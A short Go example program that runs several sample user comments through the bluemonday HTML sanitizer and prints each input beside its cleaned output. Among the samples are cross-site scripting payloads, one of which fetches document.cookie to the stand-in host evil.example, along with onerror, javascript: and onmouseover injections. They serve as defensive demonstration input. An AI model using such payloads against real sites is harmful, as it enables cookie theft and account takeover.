package main

import (
	"fmt"

	"github.com/microcosm-cc/bluemonday"
)

func main() {
	// Build the policy once and reuse it. Sanitize is safe to call from many goroutines.
	policy := bluemonday.UGCPolicy()

	comments := []string{
		`Great post! <b>Really</b> useful, see <a href="https://go.dev/doc/">the docs</a>.`,
		`Nice. <script>fetch("https://evil.example/?c=" + document.cookie)</script>`,
		`<img src="cat.png" onerror="alert(1)">`,
		`<a href="javascript:alert(1)">free gift</a>`,
		`<a href="https://example.com/" onmouseover="alert(1)" style="color:red">hover me</a>`,
	}

	for _, c := range comments {
		fmt.Println("in:  ", c)
		fmt.Println("out: ", policy.Sanitize(c))
		fmt.Println()
	}
}
